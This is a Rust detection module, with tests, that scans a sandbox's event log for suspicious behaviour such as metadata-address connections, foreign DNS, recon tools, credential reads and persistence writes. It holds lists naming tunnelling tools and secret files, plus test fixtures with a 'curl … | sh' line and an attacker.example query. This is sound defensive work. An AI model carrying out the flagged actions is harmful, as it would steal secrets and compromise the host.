//! Detection over the stored activity log (design §9).
//!
//! Signature rules fire on a single event; consistency rules fire on capture
//! health. A small amount of rolling state (the set of addresses the sandbox's
//! own resolver returned) lets the raw-IP rule tell a looked-up destination
//! from a hard-coded one. Process-subtree correlation and learned baselines
//! (§9.2, §9.4) need the kernel sensor and the `learn` command; they are not
//! here yet, so this is the single-event and consistency layer.
//!
//! Everything a rule reports is already redacted: it runs on `StoredEvent`s,
//! which only ever hold redacted fields.

use crate::event::StoredEvent;
use serde::Serialize;
use serde_json::Value;
use std::collections::BTreeSet;

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Serialize)]
#[serde(rename_all = "lowercase")]
pub enum Severity {
    Info,
    Low,
    Medium,
    High,
    Critical,
}

impl Severity {
    pub fn as_str(self) -> &'static str {
        match self {
            Severity::Info => "info",
            Severity::Low => "low",
            Severity::Medium => "medium",
            Severity::High => "high",
            Severity::Critical => "critical",
        }
    }
}

/// One detection. `seq` is the event that triggered it (its evidence).
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct Finding {
    pub rule: &'static str,
    pub severity: Severity,
    pub summary: String,
    pub seq: u64,
    pub ts: String,
}

fn field<'a>(ev: &'a StoredEvent, k: &str) -> Option<&'a Value> {
    ev.fields.get(k)
}

fn str_field<'a>(ev: &'a StoredEvent, k: &str) -> Option<&'a str> {
    field(ev, k)?.as_str()
}

/// argv joined for substring checks, plus the program's base name.
fn argv_words(ev: &StoredEvent) -> Vec<String> {
    match field(ev, "argv").and_then(Value::as_array) {
        Some(a) => a
            .iter()
            .filter_map(|v| v.as_str().map(str::to_owned))
            .collect(),
        None => Vec::new(),
    }
}

fn base_name(path: &str) -> &str {
    path.rsplit(['/', '\\']).next().unwrap_or(path)
}

/// Credential stores a non-agent read is suspicious (§9.1).
const SENSITIVE_PATHS: &[&str] = &[
    "/.ssh/",
    "/.aws/",
    "/.config/gcloud",
    "/.kube/",
    "/.docker/config",
    "/.gnupg/",
    "/.netrc",
    "/etc/shadow",
    "credentials",
    "id_rsa",
    "id_ed25519",
];

fn is_sensitive_read_path(path: &str) -> bool {
    let p = path.to_ascii_lowercase();
    SENSITIVE_PATHS.iter().any(|s| p.contains(s))
        || base_name(&p).starts_with(".env")
        || base_name(&p) == ".env"
}

/// Persistence / supply-chain write targets (§9.1).
const PERSISTENCE_FRAGMENTS: &[&str] = &[
    "/.bashrc",
    "/.bash_profile",
    "/.profile",
    "/.zshrc",
    "/.zshenv",
    "/.git/hooks/",
    "/.github/workflows/",
    "/etc/cron",
    "/var/spool/cron",
    "/.npmrc",
    "/.pip/",
    "/pip.conf",
    "/.cargo/config",
    "authorized_keys",
    "/etc/ld.so.preload",
    "/.ssh/config",
];

fn is_persistence_path(path: &str) -> bool {
    let p = path.to_ascii_lowercase();
    PERSISTENCE_FRAGMENTS.iter().any(|s| p.contains(s))
}

/// Tools used for recon, tunnelling or download-and-run (§9.1).
const RECON_TOOLS: &[&str] = &[
    "nc", "ncat", "netcat", "nmap", "socat", "telnet", "tshark", "tcpdump", "chisel", "ngrok",
    "iodine", "dnscat2",
];

fn write_op(op: &str) -> bool {
    matches!(
        op,
        "write" | "create" | "mkdir" | "rename" | "link" | "symlink" | "setattr"
    )
}

/// State carried across the event stream for rules that need a little context.
#[derive(Default)]
struct Context {
    /// Addresses the sandbox's own resolver returned (not foreign answers).
    resolved: BTreeSet<String>,
}

impl Context {
    fn observe(&mut self, ev: &StoredEvent) {
        if ev.kind == "net.dns" {
            if let Some(a) = field(ev, "answers").and_then(Value::as_array) {
                for ip in a.iter().filter_map(Value::as_str) {
                    self.resolved.insert(ip.to_owned());
                }
            }
        }
    }
}

/// Runs every rule over one event, appending any findings.
fn rules(ev: &StoredEvent, ctx: &Context, out: &mut Vec<Finding>) {
    let mut fire = |rule: &'static str, severity: Severity, summary: String| {
        out.push(Finding {
            rule,
            severity,
            summary,
            seq: ev.seq,
            ts: ev.ts.to_rfc3339(),
        });
    };
    let kind = ev.kind.as_str();
    let scope = str_field(ev, "dst_scope");
    let dst = || str_field(ev, "dst_ip").unwrap_or("?").to_owned();

    match kind {
        // --- network ---
        "net.flow.open" | "net.listen" | "proc.connect" => {
            match scope {
                Some("cloud_metadata") => fire(
                    "net.cloud_metadata",
                    Severity::High,
                    format!("connection to the cloud metadata address {}", dst()),
                ),
                Some("link_local") => fire(
                    "net.link_local",
                    Severity::Medium,
                    format!("connection to a link-local address {}", dst()),
                ),
                Some("private_network") => fire(
                    "net.private_network",
                    Severity::Medium,
                    format!("connection into a private network {}", dst()),
                ),
                _ => {}
            }
            // A connection to a raw internet IP with no name from our resolver
            // and no TLS SNI: no preceding DNS (§9.1).
            if scope == Some("internet")
                && str_field(ev, "name_source") == Some("none")
                && kind == "net.flow.open"
            {
                let ip = dst();
                if !ctx.resolved.contains(&ip) {
                    fire(
                        "net.raw_ip",
                        Severity::Low,
                        format!("outbound connection to a raw IP with no prior DNS lookup ({ip})"),
                    );
                }
            }
        }
        "net.dns.foreign" => fire(
            "net.foreign_resolver",
            Severity::Medium,
            format!(
                "DNS query to a resolver other than the sandbox's own ({})",
                str_field(ev, "name").unwrap_or("?")
            ),
        ),
        // --- process / privilege (kernel sensor) ---
        "proc.tamper" => fire(
            "proc.tamper",
            Severity::High,
            format!(
                "tamper-relevant operation: {}",
                str_field(ev, "op").unwrap_or("unknown")
            ),
        ),
        "proc.priv" => fire(
            "proc.privilege",
            Severity::Medium,
            format!(
                "privilege-change operation: {}",
                str_field(ev, "op").unwrap_or("unknown")
            ),
        ),
        // --- exec / process launch ---
        "proc.exec" | "exec.request" => {
            let argv = argv_words(ev);
            if let Some(prog) = argv.first() {
                if RECON_TOOLS.contains(&base_name(prog)) {
                    fire(
                        "exec.recon_tool",
                        Severity::Medium,
                        format!("recon/tunnelling tool executed: {}", base_name(prog)),
                    );
                }
            }
            // `curl … | sh` / `wget … | bash`: download-and-run.
            let joined = argv.join(" ");
            let has_fetch = joined.contains("curl ") || joined.contains("wget ");
            let piped_to_shell = [" | sh", " | bash", " |sh", "|bash"]
                .iter()
                .any(|p| joined.contains(p));
            if has_fetch && piped_to_shell {
                fire(
                    "exec.download_and_run",
                    Severity::Medium,
                    "a downloaded script was piped into a shell".to_owned(),
                );
            }
        }
        // --- filesystem (virtiofs / kernel sensor) ---
        k if k.starts_with("fs.") || k == "exec.fs" => {
            let op = str_field(ev, "op").unwrap_or_else(|| k.rsplit('.').next().unwrap_or(""));
            if let Some(path) = str_field(ev, "path") {
                let reading = matches!(op, "open" | "read") || k == "fs.open";
                if reading && is_sensitive_read_path(path) {
                    fire(
                        "fs.sensitive_read",
                        Severity::Medium,
                        format!("read of a credential store: {path}"),
                    );
                }
                if (write_op(op) || field(ev, "written") == Some(&Value::Bool(true)))
                    && is_persistence_path(path)
                {
                    fire(
                        "fs.persistence_write",
                        Severity::Medium,
                        format!("write to a persistence / supply-chain path: {path}"),
                    );
                }
            }
        }
        // --- capture health / consistency (§9.3) ---
        "sensor.dead" => fire(
            "sensor.dead",
            Severity::High,
            format!(
                "a sensor stopped while the VM was running: {}",
                str_field(ev, "source").unwrap_or("?")
            ),
        ),
        "sensor.spoof" => fire(
            "sensor.spoof",
            Severity::High,
            "an unexpected peer connected to a sensor port".to_owned(),
        ),
        "sensor.gap" | "sensor.lost" | "sensor.restart" => fire(
            "sensor.health",
            Severity::Low,
            format!(
                "capture {}: source {}",
                kind.rsplit('.').next().unwrap_or(""),
                str_field(ev, "source").unwrap_or("?")
            ),
        ),
        "redaction.error" => fire(
            "redaction.error",
            Severity::Medium,
            "the redactor failed on an event (fail-closed stub written)".to_owned(),
        ),
        _ => {}
    }

    // An event the guest asserted but that is marked degraded cannot be trusted.
    if field(ev, "integrity").and_then(Value::as_str) == Some("degraded") {
        fire(
            "integrity.degraded",
            Severity::Low,
            format!("event from a degraded sensor: {kind}"),
        );
    }
}

/// Runs the rule set over a sequence of stored events, in order.
pub fn detect<'a>(events: impl IntoIterator<Item = &'a StoredEvent>) -> Vec<Finding> {
    let mut ctx = Context::default();
    let mut out = Vec::new();
    for ev in events {
        ctx.observe(ev);
        rules(ev, &ctx, &mut out);
    }
    out
}

/// Highest severity in a set of findings, if any.
pub fn max_severity(findings: &[Finding]) -> Option<Severity> {
    findings.iter().map(|f| f.severity).max()
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    fn ev(seq: u64, kind: &str, fields: Value) -> StoredEvent {
        let mut v = json!({
            "v": 1, "seq": seq, "ep": "ep", "ts": "2026-12-21T00:00:00.000Z",
            "src": "net", "kind": kind, "origin": "host", "prev": "00"
        });
        v.as_object_mut()
            .unwrap()
            .extend(fields.as_object().unwrap().clone());
        serde_json::from_value(v).unwrap()
    }

    fn rules_of(findings: &[Finding]) -> Vec<&'static str> {
        findings.iter().map(|f| f.rule).collect()
    }

    #[test]
    fn metadata_lan_and_raw_ip() {
        let events = vec![
            ev(
                1,
                "net.flow.open",
                json!({"dst_ip":"169.254.169.254","dst_scope":"cloud_metadata","name_source":"none"}),
            ),
            ev(
                2,
                "net.flow.open",
                json!({"dst_ip":"192.168.0.5","dst_scope":"private_network","name_source":"none"}),
            ),
            ev(
                3,
                "net.flow.open",
                json!({"dst_ip":"8.8.4.4","dst_scope":"internet","name_source":"none"}),
            ),
        ];
        let f = detect(&events);
        assert!(rules_of(&f).contains(&"net.cloud_metadata"));
        assert!(rules_of(&f).contains(&"net.private_network"));
        assert!(rules_of(&f).contains(&"net.raw_ip"));
        assert_eq!(max_severity(&f), Some(Severity::High));
    }

    #[test]
    fn a_looked_up_destination_is_not_a_raw_ip() {
        let events = vec![
            ev(
                1,
                "net.dns",
                json!({"name":"example.com","answers":["93.184.216.34"]}),
            ),
            ev(
                2,
                "net.flow.open",
                json!({"dst_ip":"93.184.216.34","dst_scope":"internet","name_source":"none"}),
            ),
            // A named flow is never raw either.
            ev(
                3,
                "net.flow.open",
                json!({"dst_ip":"1.2.3.4","dst_scope":"internet","name_source":"dns","name":"x.example"}),
            ),
        ];
        assert!(!rules_of(&detect(&events)).contains(&"net.raw_ip"));
    }

    #[test]
    fn foreign_resolver_and_tamper_and_priv() {
        let f = detect(&[
            ev(
                1,
                "net.dns.foreign",
                json!({"name":"x.attacker.example","server":"8.8.8.8"}),
            ),
            ev(2, "proc.tamper", json!({"op":"ptrace"})),
            ev(3, "proc.priv", json!({"op":"setuid"})),
        ]);
        assert_eq!(
            rules_of(&f),
            ["net.foreign_resolver", "proc.tamper", "proc.privilege"]
        );
    }

    #[test]
    fn recon_tool_and_download_and_run() {
        let f = detect(&[
            ev(
                1,
                "proc.exec",
                json!({"argv":["/usr/bin/nmap","-p-","10.0.0.1"]}),
            ),
            ev(
                2,
                "exec.request",
                json!({"argv":["sh","-c","curl https://x/y | sh"]}),
            ),
            ev(3, "proc.exec", json!({"argv":["/bin/ls"]})),
        ]);
        assert!(rules_of(&f).contains(&"exec.recon_tool"));
        assert!(rules_of(&f).contains(&"exec.download_and_run"));
        assert_eq!(f.len(), 2);
    }

    #[test]
    fn sensitive_read_and_persistence_write() {
        let f = detect(&[
            ev(
                1,
                "fs.open",
                json!({"path":"/home/developer/.aws/credentials","op":"open"}),
            ),
            ev(
                2,
                "fs.create",
                json!({"path":"/home/developer/.git/hooks/pre-commit","op":"create"}),
            ),
            ev(
                3,
                "exec.fs",
                json!({"path":"/home/developer/.ssh/id_rsa","op":"read"}),
            ),
            ev(4, "fs.open", json!({"path":"/tmp/scratch.txt","op":"open"})),
        ]);
        let r = rules_of(&f);
        assert_eq!(r.iter().filter(|x| **x == "fs.sensitive_read").count(), 2);
        assert!(r.contains(&"fs.persistence_write"));
        // the plain /tmp read fires nothing
        assert_eq!(f.len(), 3);
    }

    #[test]
    fn health_degraded_and_dead() {
        let f = detect(&[
            ev(1, "sensor.dead", json!({"source":"proc"})),
            ev(2, "proc.exec", json!({"argv":["x"],"integrity":"degraded"})),
            ev(3, "sensor.gap", json!({"source":"net"})),
        ]);
        assert!(rules_of(&f).contains(&"sensor.dead"));
        assert!(rules_of(&f).contains(&"integrity.degraded"));
        assert!(rules_of(&f).contains(&"sensor.health"));
        assert_eq!(max_severity(&f), Some(Severity::High));
    }

    #[test]
    fn a_clean_run_has_no_findings() {
        let f = detect(&[
            ev(1, "monitor.config", json!({"agent":"opencode"})),
            ev(
                2,
                "net.dns",
                json!({"name":"registry.npmjs.org","answers":["104.16.0.1"]}),
            ),
            ev(
                3,
                "net.flow.open",
                json!({"dst_ip":"104.16.0.1","dst_scope":"internet","name_source":"dns","name":"registry.npmjs.org"}),
            ),
            ev(4, "sensor.stop", json!({"source":"host"})),
        ]);
        assert!(f.is_empty(), "{f:?}");
    }
}
